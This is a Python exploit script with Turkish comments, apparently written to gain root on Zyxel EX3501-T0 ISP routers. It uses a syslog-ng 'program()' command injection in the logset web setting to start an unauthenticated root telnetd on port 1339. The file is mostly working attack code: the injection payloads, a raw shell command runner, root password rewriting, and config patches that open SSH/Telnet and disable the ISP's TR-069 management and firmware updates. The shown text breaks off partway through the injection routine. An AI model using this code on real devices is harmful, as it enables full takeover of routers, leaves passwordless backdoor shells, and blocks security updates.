#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ex3501_root.py - Zyxel EX3501-T0 (Turk Telekom HGW) root erisim araci
=======================================================================

Bu script, stok (orijinal) firmware uzerinde calisan Zyxel EX3501-T0 modemde
root (superuser) hesabini ACAR, sifresini OGRENIR veya DEGISTIRIR ve istege
bagli olarak SSH / Telnet erisimini kalici hale getirir.

Bootloader / kernel / rootfs bolumlerine HICBIR SEY YAZMAZ. Yalnizca kalici
veri alanindaki (/data) yapilandirma dosyasini (zcfg_config.json) ve kullanici
alanindaki kucuk bir wrapper dosyasini (/data/x) duzenler. Tum islemler geri
alinabilir; her adimda yedek alinir.

--------------------------------------------------------------------------------
CALISMA PRENSIBI (EX3501-T0'da dogrulandi)
--------------------------------------------------------------------------------

1. [Enjeksiyon]  CVE-2026-6952 / syslog-ng "program()" enjeksiyonu.
                 Kimligi dogrulanmis web oturumu uzerinden
                 /cgi-bin/DAL?oid=logset nesnesinin LogServer alanina bir
                 syslog-ng "program()" hedefi enjekte edilir. Bu hedef root
                 olarak calisir ve sifresiz bir telnetd baslatir (port 1339).
                 Boylece GECICI bir root shell elde edilir (uid=0).

2. [Sifre]       Cihazin /data/zy_shadow dosyasindaki root SHA-512 hash'i
                 okunur. Istenen sifreyle eslesiyorsa sifre "ogrenilir";
                 eslesmiyorsa yeni sifre icin hash uretilip config'e yazilir.

3. [Config yama] /data/zcfg_config.json dosyasinda su alanlar duzenlenir:
                   * X_ZYXEL_LoginCfg.LogGp[].Account[root]: Enabled + shadow
                     + admin/sUser Privilege (web yetkisi; Superonline icin)
                   * X_TTNET.Users.User[root]: Enable + Allowed_LA_Protocols
                   * X_TTNET.Users.User[admin]: Allowed_LA_Protocols
                   * X_ZYXEL_RemoteManagement.Service (SSH/TELNET): LAN_ONLY
                   * X_TTNET.UserInterface.LocalAccess: port 22,23 + SSH,TELNET
                 Bu, root'un WEB arayuzde ve SSH/Telnet'te giris yapabilmesini
                 saglar. NOT: Web arayuz sifresi ile SSH sifresi AYNI config
                 alanindan okunur; bu yama her ikisini de acar.
                 Superonline yaziliminda X_TTNET yoktur; root'un web yetkisi
                 LoginCfg root.Privilege alanina admin yetkisi kopyalanarak
                 acilir.
                   * ManagementServer: EnableCWMP / PeriodicInformEnable /
                     STUNEnable / UpgradesManaged -> false (ISP TR-069 erisimi
                     ve uzaktan firmware guncellemesi kapatilir)
                   * ManagementServer.URL bosaltilir + X_ZYXEL_LockACSURL=true
                     (ACS adresi Option43 ile yeniden enjekte edilemesin)
                   * UserInterface.AutoUpdateServer / UserUpdateServer -> bos
                     (otomatik guncelleme sunuculari kapatilir)

4. [Reboot]      Config dosyasi, calisan zcmd sureci durdurulduktan sonra
                 atomik olarak yazilir ve cihaz yeniden baslatilir. Reboot
                 sonrasi yama dogrulanir.

5. [Temizlik]    Enjekte edilen logset payload'i geri alinir ve /data/x
                 wrapper dosyasi silinir.

--------------------------------------------------------------------------------
GEREKSINIMLER
--------------------------------------------------------------------------------

  - Python 3.8+ (yalnizca standart kutuphane: socket, base64, hashlib, json)
  - pycryptodome  (web oturum acmak / sifreleme icin)  -> pip install pycryptodome
  - requests      (web istekleri icin)                 -> pip install requests
  - paramiko      (SSH dogrulama icin, OPSIYONEL)      -> pip install paramiko

  Tek satirda:
      pip install requests pycryptodome paramiko

--------------------------------------------------------------------------------
KULLANIM
--------------------------------------------------------------------------------

  # 1) Sadece durumu gor (yazmaz):
  python ex3501_root.py status --admin-pass "ADMIN_SIFRENIZ"

  # 2) Root sifresini ogren / degistir (etkilesimli sorular):
  python ex3501_root.py root --admin-pass "ADMIN_SIFRENIZ"

  # 3) Tum kimlik bilgileri komut satirindan (onay sormaz):
  python ex3501_root.py root --ip 192.168.1.1 \
      --admin-user admin --admin-pass "ADMIN_SIFRENIZ" --root-pass "YENI_ROOT_SIFRENIZ"

  # 4) Enjeksiyonu ve yamayi geri al:
  python ex3501_root.py restore --admin-pass "ADMIN_SIFRENIZ"

--------------------------------------------------------------------------------
GUVENLIK UYARISI
--------------------------------------------------------------------------------

  Bu script yalnizca EGITIM / ARASTIRMA amaclidir ve yalnizca KENDI cihazinizda
  kullanilmalidir. Router yapilandirmasini degistirmek garanti kapsamini
  bozabilir, yapilandirmayi bozabilir ve ileride yayinlanacak yazilim
  guncellemeleri ile uyumsuzluk yaratabilir. Hicbir garanti verilmez;
  sorumluluk kullaniciya aittir. Cihazin kendi aginizda (LAN) olmasi gerekir.
"""
import argparse
import base64
import getpass
import hashlib
import ipaddress
import json
import os
import random
import re
import socket
import sys
import time

try:
    import requests
    from Crypto.Cipher import AES, PKCS1_v1_5
    from Crypto.PublicKey import RSA
    from Crypto.Util.Padding import pad, unpad
    HAVE_CRYPTO = True
except ImportError:
    HAVE_CRYPTO = False

try:
    import paramiko
    HAVE_PARAMIKO = True
except ImportError:
    HAVE_PARAMIKO = False

# --------------------------------------------------------------------------
# Sabitler
# --------------------------------------------------------------------------
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.join(HERE, "work")

CONFIG_PATH = "/data/zcfg_config.json"        # kalici config (jffs2)
WRAPPER_PATH = "/data/x"                       # gecici root shell wrapper
SHELL_PORT = 1339                              # gecici telnetd root portu
SSH_PORT = 22
TELNET_PORT = 23

DEFAULT_IP = "192.168.1.1"
DEFAULT_ADMIN_USER = "admin"

ROOT_SHADOW_SHA512 = None  # cihazdan ogrenilir

OK, INFO, WARN, FAIL = "[+]", "[i]", "[!]", "[-]"


def log(msg=""):
    print(msg, flush=True)


# ==========================================================================
# SHA-512 crypt (glibc $6$) - dis bagimlilik (crypt modulu) gerektirmez
# ==========================================================================
def _b64_24bit(b2, b1, b0, n, out):
    itoa64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
    w = (b2 << 16) | (b1 << 8) | b0
    for _ in range(n):
        out.append(itoa64[w & 0x3F])
        w >>= 6


def sha512_crypt(password: bytes, salt: bytes, rounds: int = 5000) -> str:
    """glibc SHA-crypt ($6$), Drepper spec (OpenSSL passwd -6 ile birebir)."""
    pw, s = password, salt
    pwlen, slen = len(pw), len(s)

    a = hashlib.sha512(pw + s)
    digest_b = hashlib.sha512(pw + s + pw).digest()
    a.update(digest_b * (pwlen // 64))
    if pwlen % 64:
        a.update(digest_b[:pwlen % 64])
    cnt = pwlen
    while cnt > 0:
        a.update(digest_b if cnt & 1 else pw)
        cnt >>= 1
    digest_a = a.digest()

    dp = hashlib.sha512(pw * pwlen).digest()
    p_seq = (dp * (pwlen // 64 + 1))[:pwlen]
    ds = hashlib.sha512(s * (16 + digest_a[0])).digest()
    s_seq = (ds * (slen // 64 + 1))[:slen] if slen else b""

    for i in range(rounds):
        hc = hashlib.sha512()
        if i & 1:
            hc.update(p_seq)
        else:
            hc.update(digest_a)
        if i % 3:
            hc.update(s_seq)
        if i % 7:
            hc.update(p_seq)
        if i & 1:
            hc.update(digest_a)
        else:
            hc.update(p_seq)
        digest_a = hc.digest()

    b = digest_a
    out = []
    order = [(0, 21, 42), (22, 43, 1), (44, 2, 23), (3, 24, 45),
             (25, 46, 4), (47, 5, 26), (6, 27, 48), (28, 49, 7),
             (50, 8, 29), (9, 30, 51), (31, 52, 10), (53, 11, 32),
             (12, 33, 54), (34, 55, 13), (56, 14, 35), (15, 36, 57),
             (37, 58, 16), (59, 17, 38), (18, 39, 60), (40, 61, 19),
             (62, 20, 41)]
    for i2, i1, i0 in order:
        _b64_24bit(b[i2], b[i1], b[i0], 4, out)
    _b64_24bit(0, 0, b[63], 2, out)
    return "$6$%s$%s" % (salt.decode(), "".join(out))


def make_shadow_line(root_pw):
    salt = "".join(random.choice(
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
        for _ in range(8)).encode()
    h = sha512_crypt(root_pw.encode(), salt)
    days = int(time.time() // 86400)
    return "root:%s:%d::::::\n" % (h, days)


def shadow_matches(current_shadow, password):
    """Mevcut root hash'i secilen sifreyle uyusuyor mu?"""
    if not current_shadow:
        return False
    first = current_shadow.strip().split("\n")[0]
    parts = first.split(":")
    if len(parts) < 2 or not parts[1].startswith("$6$"):
        return False
    try:
        _, _, salt, _ = parts[1].split("$", 3)
    except ValueError:
        return False
    if "rounds=" in salt:
        return False
    return sha512_crypt(password.encode(), salt.encode()) == parts[1]


# ==========================================================================
# Yardimcilar
# ==========================================================================
def port_open(host, port, timeout=2.5, source_ip=None):
    try:
        kw = {"timeout": timeout}
        if source_ip:
            kw["source_address"] = (source_ip, 0)
        socket.create_connection((host, port), **kw).close()
        return True
    except OSError:
        return False


def wait_port(host, port, deadline_s, want=True, settle=3.0, source_ip=None):
    t0 = time.time()
    while time.time() - t0 < deadline_s:
        if port_open(host, port, source_ip=source_ip) == want:
            if want and settle:
                time.sleep(settle)
            return True
        time.sleep(2)
    return False


def wait_web_ready(host, deadline_s, settle=5.0, source_ip=None):
    """Router reboot sonrasi WEB ARAYUZU gercekten hazir olana kadar bekler.

    `wait_port` sadece TCP portunun acilmasini bekler; ancak port acildiktan
    sonra zhttpd login sayfasini henuz sunamayabilir. Bu fonksiyon, login
    sayfasinin HTTP 200 ile gercekten dondugunu dogrular (port degil, islev).
    """
    import urllib.request
    t0 = time.time()
    saw_port = False
    while time.time() - t0 < deadline_s:
        # 1) once port acik mi?
        if not port_open(host, 80, source_ip=source_ip):
            time.sleep(2)
            continue
        if not saw_port:
            saw_port = True
        # 2) port acik; simdi login sayfasi gercekten donduruluyor mu?
        try:
            req = urllib.request.Request(
                "http://%s/" % host,
                headers={"User-Agent": "Mozilla/5.0"},
            )
            resp = urllib.request.urlopen(req, timeout=8)
            body = resp.read()
            # login sayfasi: 200 + anlamli HTML icerik (beyaz sayfa degil)
            if resp.status == 200 and len(body) > 200:
                # icerikte login/parola ipucu var mi? (tam yuklendi demektir)
                txt = body.decode("utf-8", "replace")
                if any(k in txt.lower() for k in
                       ("login", "password", "parola", "zyxel", "input")):
                    time.sleep(settle)
                    return True
        except Exception:
            pass
        time.sleep(2)
    return False


def detect_local_subnet_ip(router_ip):
    try:
        r_ip = ipaddress.IPv4Address(router_ip)
        net = ipaddress.IPv4Network("%s/24" % r_ip, strict=False)
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.connect((str(r_ip), 80))
            local_ip = ipaddress.IPv4Address(probe.getsockname()[0])
        finally:
            probe.close()
        if local_ip in net:
            return str(local_ip)
    except (OSError, ValueError):
        pass
    return None


# ==========================================================================
# Web istemcisi (AES sarmali + CSRFToken)
# ==========================================================================
class AuthError(RuntimeError):
    pass


class Zyxel:
    def __init__(self, host, user, password="", timeout=15.0):
        self.host = host
        self.user = user
        self.password = password
        self.timeout = timeout
        self.s = requests.Session()
        self.s.headers.update({
            "If-Modified-Since": "Thu, 01 Jun 1970 00:00:00 GMT",
            "User-Agent": "Mozilla/5.0",
        })
        self.csrf = None
        self.aes_key = None

    @property
    def base(self):
        return "http://%s" % self.host

    def login(self):
        if not self.password:
            raise AuthError("web admin sifresi gerekli (--admin-pass)")
        pub = self.s.get(self.base + "/getRSAPublickKey", timeout=self.timeout)
        pub.raise_for_status()
        rsa_key = RSA.import_key(pub.json()["RSAPublicKey"])
        aes_b64 = base64.b64encode(os.urandom(32)).decode()
        iv_b64 = base64.b64encode(os.urandom(32)).decode()
        self.aes_key = base64.b64decode(aes_b64)
        iv = base64.b64decode(iv_b64)[:16]
        body = {
            "Input_Account": self.user,
            "Input_Passwd": base64.b64encode(self.password.encode()).decode(),
            "currLang": "en",
            "RememberPassword": "0",
            "SHA512_password": False,
        }
        payload = {
            "content": base64.b64encode(
                AES.new(self.aes_key, AES.MODE_CBC, iv)
                .encrypt(pad(json.dumps(body).encode(), 16))).decode(),
            "key": base64.b64encode(
                PKCS1_v1_5.new(rsa_key).encrypt(aes_b64.encode())).decode(),
            "iv": iv_b64,
        }
        res = self._dec(self.s.post(self.base + "/UserLogin",
                                    data=json.dumps(payload),
                                    timeout=self.timeout).json())
        self.csrf = res.get("sessionkey") if isinstance(res, dict) else None
        if not self.csrf:
            raise AuthError("login basarisiz (kullanici/sifre?): %s"
                            % json.dumps(res)[:200])
        return res

    def _dec(self, data):
        if not isinstance(data, dict) or "content" not in data:
            return data
        iv = base64.b64decode(data.get("iv", ""))[:16]
        raw = AES.new(self.aes_key, AES.MODE_CBC, iv).decrypt(
            base64.b64decode(data["content"]))
        return json.loads(unpad(raw, 16))

    def _call(self, method, path, obj=None):
        headers = {"CSRFToken": self.csrf} if self.csrf else {}
        body = None
        if obj is not None:
            iv = os.urandom(16)
            ct = AES.new(self.aes_key, AES.MODE_CBC, iv).encrypt(
                pad(json.dumps(obj).encode(), 16))
            body = json.dumps({
                "content": base64.b64encode(ct).decode(),
                "iv": base64.b64encode(iv).decode(),
            })
            headers["Content-Type"] = "application/json"
        res = self.s.request(method, self.base + path, headers=headers,
                             data=body, timeout=max(self.timeout, 30.0))
        try:
            out = self._dec(res.json())
        except Exception:
            return {"_raw": res.text[:400], "_status": res.status_code}
        if isinstance(out, dict) and out.get("sessionkey"):
            self.csrf = out["sessionkey"]
        return out

    def dal(self, oid):
        return self._call("GET", "/cgi-bin/DAL?oid=%s" % oid)

    def put_dal(self, oid, obj):
        return self._call("PUT", "/cgi-bin/DAL?oid=%s" % oid, obj)

    def objects(self, oid):
        res = self.dal(oid)
        if not isinstance(res, dict) or "Object" not in res:
            raise AuthError("oturum gecersiz veya oid reddedildi: %s"
                            % json.dumps(res)[:200])
        return res["Object"]

    def web_backup_config(self):
        """Web arayuzu uzerinden (root shell OLMADAN) sifreli config yedegi alir.

        Zyxel'in kendi BackupRestore.cgi endpoint'i config'i AES sifreli
        'content' olarak dondurur. Bu, islem yapilmadan ONCE alinabilen
        orijinal yedektir; geri yukleme icin ayni endpoint (type=restore)
        kullanilir. Geri donus: dict {"content": <base64 sifreli>, ...}
        """
        r = self.s.get(self.base + "/cgi-bin/BackupRestore.cgi?type=backup",
                       timeout=self.timeout, verify=False)
        r.raise_for_status()
        return r.json()


# ==========================================================================
# CVE-2026-6952 logset enjeksiyonu (gecici root shell)
# ==========================================================================
def validate_wrapper(path):
    if not path or ".." in path or not re.fullmatch(r"/[A-Za-z0-9._/-]+", path):
        raise ValueError("Gecersiz wrapper yolu: %r" % path)
    return path


def payloads(wrapper, port):
    validate_wrapper(wrapper)
    if not (1 <= port <= 65535):
        raise ValueError("Gecersiz port: %d" % port)
    a = ('0.0.0.0");program("echo \'#!/bin/sh\'>%s;'
         'echo \'exec /bin/ash\'>>%s;chmod +x %s");};#' %
         (wrapper, wrapper, wrapper))
    b = ('0.0.0.0");program("[ -x %s ] && /usr/sbin/telnetd -l %s -p %d");};#'
         % (wrapper, wrapper, port))
    return a, b


def sh(host, port, cmds, wait=1.0, timeout=30.0, source_ip=None):
    """Gecici root shell'e TCP baglanip komutlari sirayla calistirir."""
    kw = {"timeout": 10.0}
    if source_ip:
        kw["source_address"] = (source_ip, 0)
    sock = socket.create_connection((host, port), **kw)
    sock.settimeout(timeout)
    time.sleep(0.7)
    try:
        sock.recv(4096)
    except OSError:
        pass
    results = []
    try:
        for seq, cmd in enumerate(cmds, 1):
            tag = "__DONE_%d__" % seq
            marker_re = re.compile(re.escape(tag) + r"(\d+)__")
            sock.sendall(("(%s); echo %s$?__\n" % (cmd, tag)).encode())
            buf, deadline = b"", time.time() + timeout
            matched = None
            while True:
                remaining = deadline - time.time()
                if remaining <= 0:
                    break
                sock.settimeout(remaining)
                try:
                    chunk = sock.recv(65536)
                    if not chunk:
                        break
                    buf += chunk
                    text = buf.decode("utf-8", "replace")
                    for cand in marker_re.finditer(text):
                        matched = cand
                    if matched:
                        break
                except (socket.timeout, OSError):
                    break
            text = buf.decode("utf-8", "replace")
            lines = text[:matched.start()].splitlines() if matched \
                else text.splitlines()
            lines = [ln for ln in lines if tag not in ln]
            results.append((cmd, "\n".join(lines).strip()))
    finally:
        sock.close()
    return results


# ==========================================================================
# zcmd-compatible config serializer (byte-for-byte dogru yazim icin)
# ==========================================================================
def _zcmd_escape(s):
    return (s.replace("\\", "\\\\")
             .replace("/", "\\/")
             .replace('"', '\\"')
             .replace("\b", "\\b").replace("\f", "\\f")
             .replace("\n", "\\n").replace("\r", "\\r")
             .replace("\t", "\\t"))


def zcmd_dumps(obj, indent=2):
    """zcmd'nin kullandigi JSON formatina birebir uygun dumper.

    Kurallar:
      * Bos dict  -> "{\\n<indent>}"
      * Bos list  -> "[\\n<indent>]"
      * '/'       -> '\\/' (escape)
      * indent=2, keys orijinal sirasinda (dict sirasi korunur)
    """
    def _w(o, level):
        pad = " " * (indent * level)
        pad_in = " " * (indent * (level + 1))
        if isinstance(o, dict):
            if not o:
                return "{\n%s}" % pad
            items = []
            for k, v in o.items():
                items.append('%s"%s": %s' % (
                    pad_in, _zcmd_escape(str(k)), _w(v, level + 1)))
            return "{\n%s\n%s}" % (",\n".join(items), pad)
        if isinstance(o, list):
            if not o:
                return "[\n%s]" % pad
            items = [pad_in + _w(v, level + 1) for v in o]
            return "[\n%s\n%s]" % (",\n".join(items), pad)
        if isinstance(o, bool):
            return "true" if o else "false"
        if isinstance(o, int):
            return str(o)
        if isinstance(o, float):
            return str(o)
        if o is None:
            return "null"
        return '"%s"' % _zcmd_escape(str(o))

    return _w(obj, 0) + "\n"


# ==========================================================================
# Config duzenleme
# ==========================================================================
def _login_accounts(j):
    """(LogGp, Account) ciftlerini dondurur."""
    for gp in j.get("X_ZYXEL_LoginCfg", {}).get("LogGp", []):
        for acc in gp.get("Account", []):
            yield gp, acc


def edit_config(j, root_pw, opts=None):
    """Config uzerinde gerekli degisiklikleri yapar; (diff listesi) dondurur.

    opts (sozluk) secenekleri:
        enable_ssh_telnet  (bool) - SSH/Telnet protokollerini ac (varsayilan True)
        disable_tr069      (bool) - TR-069/CWMP'yi kapat (varsayilan True)
        disable_updates    (bool) - otomatik firmware guncellemesini kapat (varsayilan True)
    """
    opts = opts or {}
    enable_ssh_telnet = opts.get("enable_ssh_telnet", True)
    disable_tr069 = opts.get("disable_tr069", True)
    disable_updates = opts.get("disable_updates", True)

    diffs = []
    shadow_line = make_shadow_line(root_pw)

    # 1) LoginCfg root: Enabled + shadow
    #    NOT: Web arayuz sifresi 'Password' (_encryp1_) alanindan dogrulanir,
    #    'shadow' SSH/Telnet icindir. Ilk acilis icin admin'in mevcut
    #    ciphertext'i root'a kopyalanir (admin sifresi = root sifresi olur).
    #    Daha sonra 'dalcmd user_account edit' ile gercek degisim yapilir.
    admin_pw_cipher = None
    admin_priv = None
    admin_gp_priv = None
    s_user_priv = None
    s_user_gp_priv = None
    root_target = None
    root_gp = None
    for gp, acc in _login_accounts(j):
        uname = acc.get("Username")
        if uname == "admin":
            admin_pw_cipher = acc.get("Password")
            admin_priv = acc.get("Privilege")
            admin_gp_priv = gp.get("GP_Privilege")
        elif uname == "sUser":
            s_user_priv = acc.get("Privilege")
            s_user_gp_priv = gp.get("GP_Privilege")
        elif uname == "root":
            root_target = acc
            root_gp = gp

    # Superonline yaziliminda X_TTNET yoktur; root'un web yetkisi
    # LoginCfg root.Privilege alanindan gelir. Admin (yoksa sUser)
    # yetkisi kopyalanarak root'un web girisi acilir.
    if admin_priv is None:
        admin_priv = s_user_priv
        admin_gp_priv = s_user_gp_priv

    if root_target is not None:
        if not root_target.get("Enabled"):
            root_target["Enabled"] = True
            diffs.append("LoginCfg root Enabled -> true")
        if not shadow_matches(root_target.get("shadow"), root_pw):
            root_target["shadow"] = shadow_line
            diffs.append("LoginCfg root shadow -> yeni hash")
        # Web sifresi: admin ciphertext'ini kopyala (ayni sifre olmasi icin)
        if (admin_pw_cipher and root_target.get("Password") != admin_pw_cipher):
            root_target["Password"] = admin_pw_cipher
            diffs.append("LoginCfg root Password -> admin ciphertext (web sifresi esitlendi)")
        # Web/SSH yetkisi: root'un Privilege'i admin'inkinden farkliysa kopyala
        if admin_priv and root_target.get("Privilege") != admin_priv:
            root_target["Privilege"] = admin_priv
            diffs.append("LoginCfg root Privilege -> admin yetkisi (web)")
        if (admin_gp_priv and root_gp is not None
                and root_gp.get("GP_Privilege") != admin_gp_priv):
            root_gp["GP_Privilege"] = admin_gp_priv
            diffs.append("LoginCfg root GP_Privilege -> admin grubu")

    if enable_ssh_telnet:
        # 2) TTNET Users root/admin protokolleri
        for u in j.get("X_TTNET", {}).get("Users", {}).get("User", []):
            if u.get("Username") == "root":
                if not u.get("Enable"):
                    u["Enable"] = True
                    diffs.append("TTNET root Enable -> true")
                if u.get("Allowed_LA_Protocols") != "HTTP,HTTPS,SSH,TELNET":
                    u["Allowed_LA_Protocols"] = "HTTP,HTTPS,SSH,TELNET"
                    diffs.append("TTNET root LA -> +SSH,TELNET")
            if u.get("Username") == "admin":
                if u.get("Allowed_LA_Protocols") != "HTTP,HTTPS,FTP,SSH,TELNET":
                    u["Allowed_LA_Protocols"] = "HTTP,HTTPS,FTP,SSH,TELNET"
                    diffs.append("TTNET admin LA -> +SSH,TELNET")

        # 3) RemoteManagement SSH/TELNET -> LAN_ONLY + Enable
        for svc in j.get("X_ZYXEL_RemoteManagement", {}).get("Service", []):
            if svc.get("Name") in ("SSH", "TELNET"):
                if svc.get("Mode") != "LAN_ONLY" or not svc.get("Enable"):
                    svc["Mode"] = "LAN_ONLY"
                    svc["Enable"] = True
                    diffs.append("%s -> LAN_ONLY + Enable" % svc.get("Name"))

        # 4) LocalAccess: port 22,23 + SSH,TELNET
        la = j.get("X_TTNET", {}).get("UserInterface", {}).get("LocalAccess")
        if isinstance(la, dict):
            if (la.get("Port") != "80,443,21,22,23"
                    or "SSH" not in (la.get("Protocol") or "")):
                la["Port"] = "80,443,21,22,23"
                la["Protocol"] = "HTTP,HTTPS,FTP,SSH,TELNET"
                la["Enable"] = True
                diffs.append("LocalAccess -> +22,23 / +SSH,TELNET")

    if disable_tr069:
        # 5) ManagementServer (TR-069 / uzaktan yonetim) kapat
        #    ISP'nin cihaza uzaktan erisip config'i geri almasini, firmware
        #    guncellemesini ve reset atmasini engeller.
        ms = j.get("ManagementServer")
        if isinstance(ms, dict):
            for key in ("EnableCWMP", "PeriodicInformEnable", "STUNEnable",
                        "UpgradesManaged"):
                if ms.get(key):
                    ms[key] = False
                    diffs.append("ManagementServer.%s -> false" % key)
            # ACS URL'sini bosalt + kilitle (Option43 ile yeniden enjekte edilmesin)
            if ms.get("URL"):
                ms["URL"] = ""
                diffs.append("ManagementServer.URL -> bos (ACS kilidi)")
            if not ms.get("X_ZYXEL_LockACSURL"):
                ms["X_ZYXEL_LockACSURL"] = True
                diffs.append("ManagementServer.X_ZYXEL_LockACSURL -> true")
            if ms.get("X_ZYXEL_AllowOption43ChangeURL"):
                ms["X_ZYXEL_AllowOption43ChangeURL"] = False
                diffs.append("ManagementServer.X_ZYXEL_AllowOption43ChangeURL -> false")

    if disable_updates:
        # 6) Otomatik firmware guncellemesini kapat
        #    UserInterface.AutoUpdateServer / UserUpdateServer bos birakilir
        ui = j.get("UserInterface")
        if isinstance(ui, dict):
            for key in ("AutoUpdateServer", "UserUpdateServer"):
                if ui.get(key):
                    ui[key] = ""
                    diffs.append("UserInterface.%s -> bos" % key)
            if ui.get("UpgradeAvailable"):
                ui["UpgradeAvailable"] = False
                diffs.append("UserInterface.UpgradeAvailable -> false")

    return diffs


def config_ok(j, root_pw, opts=None):
    """Config istenen durumda mi?"""
    opts = opts or {}
    enable_ssh_telnet = opts.get("enable_ssh_telnet", True)
    disable_tr069 = opts.get("disable_tr069", True)
    disable_updates = opts.get("disable_updates", True)

    admin_priv = None
    admin_gp_priv = None
    s_user_priv = None
    s_user_gp_priv = None
    root_acc = None
    root_gp = None
    for gp, acc in _login_accounts(j):
        uname = acc.get("Username")
        if uname == "admin":
            admin_priv = acc.get("Privilege")
            admin_gp_priv = gp.get("GP_Privilege")
        elif uname == "sUser":
            s_user_priv = acc.get("Privilege")
            s_user_gp_priv = gp.get("GP_Privilege")
        elif uname == "root":
            root_acc = acc
            root_gp = gp
    if admin_priv is None:
        admin_priv = s_user_priv
        admin_gp_priv = s_user_gp_priv

    if root_acc is None or not root_acc.get("Enabled"):
        return False
    if not shadow_matches(root_acc.get("shadow"), root_pw):
        return False
    if admin_priv and root_acc.get("Privilege") != admin_priv:
        return False
    if (admin_gp_priv and root_gp is not None
            and root_gp.get("GP_Privilege") != admin_gp_priv):
        return False

    if enable_ssh_telnet:
        for svc in j.get("X_ZYXEL_RemoteManagement", {}).get("Service", []):
            if svc.get("Name") in ("SSH", "TELNET"):
                if svc.get("Mode") != "LAN_ONLY" or not svc.get("Enable"):
                    return False
        # X_TTNET yalnizca Turk Telekom yaziliminda bulunur.
        for u in j.get("X_TTNET", {}).get("Users", {}).get("User", []):
            if u.get("Username") == "root":
                if (not u.get("Enable")
                        or u.get("Allowed_LA_Protocols") != "HTTP,HTTPS,SSH,TELNET"):
                    return False
            if u.get("Username") == "admin":
                if u.get("Allowed_LA_Protocols") != "HTTP,HTTPS,FTP,SSH,TELNET":
                    return False
        la = j.get("X_TTNET", {}).get("UserInterface", {}).get("LocalAccess")
        if isinstance(la, dict):
            if (la.get("Port") != "80,443,21,22,23"
                    or "SSH" not in (la.get("Protocol") or "")
                    or not la.get("Enable")):
                return False

    if disable_tr069:
        ms = j.get("ManagementServer")
        if isinstance(ms, dict):
            if any(ms.get(k) for k in ("EnableCWMP", "PeriodicInformEnable",
                                       "STUNEnable", "UpgradesManaged")):
                return False
            if ms.get("URL") or not ms.get("X_ZYXEL_LockACSURL"):
                return False
            if ms.get("X_ZYXEL_AllowOption43ChangeURL"):
                return False

    if disable_updates:
        ui = j.get("UserInterface")
        if isinstance(ui, dict):
            if ui.get("AutoUpdateServer") or ui.get("UserUpdateServer"):
                return False
            if ui.get("UpgradeAvailable"):
                return False
    return True


# ==========================================================================
# Komut isleyicileri
# ==========================================================================
def change_root_password_via_dalcmd(host, old_pw, new_pw, source_ip=None):
    """Root web sifresini cihazin kendi DAL'i ile degistirir.

    'dalcmd user_account edit' hem LoginCfg.Password (_encryp1_) hem shadow
    alanini cihazin kendi sifrelemesiyle dogru sekilde gunceller. Bu, web
    arayuz sifresini degistirmenin TEK guvenilir yoludur (manuel _encryp1_
    uretimi cihaz-ozel anahtar gerektirir).

    Geri donus: (ok, message)
    """
    if not port_open(host, SHELL_PORT, source_ip=source_ip):
        return False, "gecici root shell (port %d) kapali" % SHELL_PORT
    cmd = ("dalcmd user_account edit --Username root --oldPw '%s' "
           "--Password '%s' --verifyNewpassword '%s' 2>&1"
           % (old_pw, new_pw, new_pw))
    res = sh(host, SHELL_PORT, [cmd], source_ip=source_ip)
    out = ""
    for _c, o in res:
        out += o + "\n"
    if "Wrong --oldPw" in out:
        return False, "eski sifre yanlis (--oldPw)"
    if "Command Successful" in out:
        return True, "sifre degistirildi"
    if "Need --oldPw" in out:
        return False, "eski sifre gerekli"
    return False, ("bilinmeyen sonuc: %s" % out.strip()[-200:])


def backup_path(args):
    if args.backup:
        return os.path.abspath(args.backup)
    return os.path.join(WORK, "logset_orig.json")


def get_password(prompt, hidden=False):
    if hidden:
        # Terminal yoksa (pipe/redirect) getpass gizli okuma yapamaz;
        # o durumda normal input()'a dus.
        if sys.stdin is not None and not sys.stdin.isatty():
            try:
                return input(prompt).strip()
            except EOFError:
                sys.exit("\n%s girdi okunamadi (terminal yok). "
                         "Komut satirindan --admin-pass / --root-pass kullanin."
                         % FAIL)
        try:
            return getpass.getpass(prompt)
        except (EOFError, KeyboardInterrupt):
            sys.exit("\n%s iptal edildi" % FAIL)
    try:
        return input(prompt).strip()
    except EOFError:
        sys.exit("\n%s girdi okunamadi (terminal yok)." % FAIL)


def do_status(args):
    if not HAVE_CRYPTO:
        sys.exit("pycryptodome gerekli: pip install requests pycryptodome")
    z = Zyxel(args.ip, args.admin_user, args.admin_pass, timeout=args.timeout)
    try:
        z.login()
    except AuthError as e:
        sys.exit("%s web giris basarisiz: %s" % (FAIL, e))
    obj = z.objects("logset")[0]
    src_ip = detect_local_subnet_ip(args.ip)
    print("LogMode   :", obj.get("LogMode"))
    print("Enable    :", obj.get("Enable"))
    print("LogServer :", json.dumps(obj.get("LogServer"))[:200])
    print("port %-5d: %s" % (SHELL_PORT,
                            "ACIK" if port_open(args.ip, SHELL_PORT, source_ip=src_ip) else "kapali"))
    print("SSH(22)   : %s" % ("ACIK" if port_open(args.ip, SSH_PORT) else "kapali"))
    print("Telnet(23): %s" % ("ACIK" if port_open(args.ip, TELNET_PORT) else "kapali"))
    return 0


def _inject_root_shell(args):
    """Gecici root shell (port 1339) baslatir."""
    path = backup_path(args)
    a, b = payloads(WRAPPER_PATH, SHELL_PORT)
    z = Zyxel(args.ip, args.admin_user, args.admin_pass, timeout=args.timeout)
    z.login()
    base = z.objects("logset")[0]
    src_ip = detect_local_subnet_ip(args.ip)

    already = bool(base.get("LogServer") and "program(" in str(base.get("LogServer")))
    if not os.path.exists(path) and not already:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(base, fh, indent=1)
        os.chmod(path, 0o600)
        log("%s Orijinal logset yedegi: %s" % (INFO, path))

    for label, spec in (("A", a), ("B", b)):
        obj = dict(base)
        obj["LogMode"] = "Remote"
        obj["Enable"] = True
        obj["LogServer"] = spec
        res = z.put_dal("logset", obj)
        log("[%s] PUT -> %s" % (label, json.dumps(res)[:120]))
        time.sleep(4)

    for attempt in range(10):
        if port_open(args.ip, SHELL_PORT, source_ip=src_ip):
            res = sh(args.ip, SHELL_PORT, ["id"], source_ip=src_ip)
            for cmd, out in res:
                if cmd == "id" and "uid=0" in out:
